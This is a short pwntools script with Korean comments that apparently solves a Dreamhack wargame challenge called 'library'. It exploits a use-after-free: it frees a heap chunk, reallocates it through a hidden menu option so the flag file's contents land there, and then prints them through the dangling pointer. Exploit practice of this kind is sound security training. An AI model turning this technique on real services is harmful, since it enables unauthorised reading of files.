from pwn import *
#p = process('./library')
p = remote('host8.dreamhack.games', 21041)

# 0x100 크기 청크 확보 (Index 0)
p.sendlineafter(': ', '1')
p.sendlineafter(': ', '1')

# 반납하여 Dangling Pointer 생성
p.sendlineafter(': ', '3')

# 비밀 메뉴로 동일 크기(0x100) 재할당 -> 플래그가 힙에 써짐
p.sendlineafter(': ', '275') # 0x113
p.sendlineafter(': ', b'/home/pwnlibrary/flag.txt')
p.sendlineafter(': ', '256')

# UAF를 이용해 해제된 포인터의 내용(Flag) 출력
p.sendlineafter(': ', '2')
p.sendlineafter(': ', '0')

p.interactive()
